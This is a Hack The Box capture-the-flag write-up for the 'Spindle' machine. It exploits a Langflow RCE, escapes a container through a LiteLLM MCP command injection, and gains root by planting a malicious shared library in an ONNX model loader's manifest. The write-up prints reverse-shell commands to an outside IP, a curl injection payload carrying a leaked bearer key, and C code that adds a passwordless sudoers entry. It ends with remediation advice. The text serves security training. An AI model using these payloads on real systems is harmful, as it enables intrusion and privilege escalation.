---
title: "Spindle"
platform: "HTB"
difficulty: "Easy"
os: "Linux"
date: 2026-12-07
summary: "A Langflow 1.10.0 RCE (CVE-2026-9198) lands in a container, the LiteLLM key in its environment plus a command injection in LiteLLM 1.83.3's MCP connection test (CVE-2026-42271) escapes to the host, and a root-run ONNX model loader that dlopen()s custom-op libraries from a litellm-writable package directory gives root."
tags: ["langflow","cve-2026-9198","litellm","cve-2026-42271","container-escape","onnxruntime","library-injection"]
order: 9
---

## User Flag
- Recon:
    - ![image](./img-01.png)
      <span class="caption">Only SSH and nginx are open, and port 80 redirects to spindle.htb, so it's a web box.</span>
- Visiting the web:
    - ![image](./img-02.png)
      <span class="caption">The site is a Langflow workspace with three Spindle flows, reachable without logging in.</span>
- We are greeted with the `LangFlow` system, so let's straight up check for the version and find CVEs
    - ![image](./img-03.png)
- Of course there is a RCE CVE (2026-9198) and a POC for this: https://www.exploit-db.com/exploits/52675
- Using it with a revshell payload:
    - `python3 exploit.py -u http://spindle.htb -c 'bash -c "bash -i >& /dev/tcp/10.10.16.245/4444 0>&1"'`
    - ![image](./img-04.png)
- Let's do lateral mvmt now:
    - ![image](./img-05.png)
      <span class="caption">Langflow keeps its secret_key in ~/.cache/langflow, readable by our shell user.</span>
- Found a secret key that might be useful later, also with `env`
    - ![image](./img-06.png)
- In this env, we see that the `OPENAI_API_BASE` is `172.17.0.1:4000`, I tried to do port forward but literally no tools can be used on the target, and no egress too.
- We can also understand that we are in a container, which LiteLLM is our route off the container onto the host, we can know this from curling the endpoint
    - ![image](./img-07.png)
- So this is a docker escape scenario
- If we curl the info endpoint
    - ![image](./img-08.png)
- We see that LiteLLM has a version of `1.83.3`, hmm, another CVE? (CVE-2026-42271)? https://horizon3.ai/attack-research/vulnerabilities/cve-2026-42271-chained-with-cve-2026-48710/ has a great article on this
- ![image](./img-09.png)
- Remember in the `env` we see that there's a key? If this endpoint is vulnerable to command injection, maybe we can send this:
```bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" \
  -H "Content-Type: application/json" \
  -d '{"transport":"stdio","command":"/bin/bash","args":["-c","bash -i >& /dev/tcp/10.10.16.245/443 0>&1"]}'
```
- start up a listener and bingo! we have escaped
- ![image](./img-10.png)

## Root Flag
- We see a docker.socks, know that docker daemon runs as root, so if we can talk to this socket and tell it to make a container and mount the host's `/` in it we can have root
- But connection failed
    - ![image](./img-11.png)
      <span class="caption">litellm can't talk to /var/run/docker.sock (permission denied), so the Docker socket route is closed.</span>
- `sudo -l` fails
- `find / -perm -4000 -type f 2>/dev/null`
    - ![image](./img-12.png)
- Ok, what stands out to me is `/usr/bin/sudo.ws`, and `/usr/bin/ntfs-3g` is a well-known problematic binary
- `sudo.ws` turns out to be version safe, what about `ntfs-3g`?
    - ![image](./img-13.png)
- Looks pretty old! Are there any CVEs?
    - ![image](./img-14.png)
- What a CVE heavy box!
- Let's see if we can be root using this
- It is... incredibly difficult (heap overflow), no PoC is available now, and will an easy box really ask for this?
- Let's think... ML models are not passive data, they're executable. Loading or running an attacker-controlled model can execute arbitrary code in the process that loads it. ONNX specifically can do this through custom operators
- ![image](./img-15.png)
- If we check out the script for loading models at `/opt/spindle/model_loader/load_model.py`
```python
#!/usr/bin/env python3
import json
import os
from pathlib import Path

import numpy as np
import onnxruntime as ort

MODEL_ROOT = Path(os.environ.get("SPINDLE_MODEL_ROOT", "/var/lib/spindle/models")).resolve()
PACKAGE = (MODEL_ROOT / "current").resolve()
MANIFEST = PACKAGE / "manifest.json"


def inside(path):
    return path == PACKAGE or PACKAGE in path.parents


def main():
    manifest = json.loads(MANIFEST.read_text())
    if manifest.get("format") != "onnx":
        raise SystemExit("unsupported model format")

    model_path = (PACKAGE / manifest["model"]).resolve()
    if not inside(model_path):
        raise SystemExit("model path escapes package")

    options = ort.SessionOptions()
    options.intra_op_num_threads = 1
    options.inter_op_num_threads = 1
    options.graph_optimization_level = ort.GraphOptimizationLevel.ORT_ENABLE_ALL

    for relative in manifest.get("custom_ops", []):
        library = (PACKAGE / relative).resolve()
        if not inside(library):
            raise SystemExit("custom op path escapes package")
        options.register_custom_ops_library(str(library))

    session = ort.InferenceSession(
        str(model_path),
        sess_options=options,
        providers=["CPUExecutionProvider"],
    )
    feeds = {}
    for item in session.get_inputs():
        values = manifest.get("inputs", {}).get(item.name)
        if values is None:
            raise SystemExit(f"missing model input: {item.name}")
        feeds[item.name] = np.asarray(values, dtype=np.int64)

    outputs = session.run(None, feeds)
    logits = outputs[0]
    print(
        f"[+] model={manifest.get('name')} inputs={sorted(feeds)} "
        f"shape={tuple(logits.shape)} argmax={int(logits[0, -1].argmax())}"
    )


if __name__ == "__main__":
    main()
```
- We can see that at lines 32, `register_custom_ops_library()` makes ONNX Runtime `dlopen()` that shared library -> run arbitrary code , and due to package dir is `drwxrwx--- litellm litellm`, we own it and can write in there including the `manifest.json` -> library injection PE?
- The loader reads `manifest.json` and, for each `custom_ops` entry, calls `register_custom_ops_library()`, which is just `dlopen()` under the hood. So i wrote a `.so` with a constructor, listed it in the manifest, and when the root loader reloaded the package it `dlopen`'d the library and ran code as root.



```python
for relative in manifest.get("custom_ops", []):
    library = (PACKAGE / relative).resolve()
    if not inside(library):
        raise SystemExit("custom op path escapes package")
    options.register_custom_ops_library(str(library))
```

- Let's write our evil code that uses the sudoers route, not the rootbash because sometimes suid breaks
```c
#include <stdlib.h>
__attribute__((constructor))
void boom(void) {
    system("echo 'litellm ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/pwn && chmod 440 /etc/sudoers.d/pwn");
} // user litellm, on ALL hosts, may run commands as (ALL) users, with NOPASSWD (no password prompt), for ALL commands
```
- `gcc -shared -fPIC -o evil.so evil.c` compile it (`-fPIC` makes the code position-independent (required, since a library gets mapped at whatever address is free, and `-shared` let's evil.so not become an executable)
- Dropping it into the package and manifest it:
    - `cp evil.so /var/lib/spindle/models/current/`
    - `cd /var/lib/spindle/models/current`
    - `python3 -c "import json;m=json.load(open('manifest.json'));m['custom_ops']=['evil.so'];json.dump(m,open('manifest.json','w'))"`
    - `sudo -i` and we are root.

- ![image](./img-16.png)

## Remediation

- **Patch Langflow and don't expose it open.** The foothold was RCE in Langflow 1.10.0 ([CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)) with a public PoC. Upgrade as soon as a fixed release is out, and don't run it internet-facing with `LANGFLOW_AUTO_LOGIN=true` / `LANGFLOW_SKIP_AUTH_AUTO_LOGIN=true` — that's basically handing out a code-execution UI. Put it behind real auth (or a VPN) and keep it off port 80 on the public interface.
- **Don't hand containers powerful keys in env.** The Langflow container had `OPENAI_API_KEY` set to a key the LiteLLM proxy accepted for its MCP admin endpoints, and `env` showed it to anyone with a shell. Give each app a scoped LiteLLM virtual key limited to the models it needs (never the master/admin key), and load secrets from a secrets manager or mounted file readable only by the app user.
- **Patch LiteLLM and lock down its MCP test endpoints.** LiteLLM 1.83.3's `/mcp-rest/test/connection` accepted a `stdio` transport with an arbitrary `command`, so the key turned into command execution on the host ([CVE-2026-42271](https://nvd.nist.gov/vuln/detail/CVE-2026-42271)). Upgrade, restrict who can call the MCP management routes, and don't bind the proxy on the Docker bridge (`172.17.0.1`) where every container can reach it; if it has to be shared, run it in its own container as a non-root user so a bug there isn't a host escape.
- **Never let a root job load code from a user-writable directory.** The root model loader read `manifest.json` from `/var/lib/spindle/models/current` (owned by `litellm`, mode `rwxrwx---`) and passed every `custom_ops` entry to `register_custom_ops_library()`, which `dlopen()`s it — so dropping a `.so` with a constructor and listing it in the manifest ran code as root. The `inside()` path check only stops path escapes, not untrusted files inside the package. Make the model directory root-owned and read-only to everyone else, drop custom-op support if you don't need it (or allowlist libraries by hash), and run the loader as an unprivileged user.
- **Keep SUID binaries up to date or drop the bit.** Not used here, but `/usr/bin/ntfs-3g` was SUID root and in the vulnerable range for a heap overflow advisory. If nobody needs to mount NTFS as a normal user, remove the SUID bit; otherwise patch it.

### References

- [CVE-2026-9198 — Langflow RCE (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [CVE-2026-42271 — LiteLLM MCP command injection (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2026-42271)
- [ONNX Runtime — Custom operators](https://onnxruntime.ai/docs/reference/operators/add-custom-op.html)
- [OWASP — Secrets Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html)
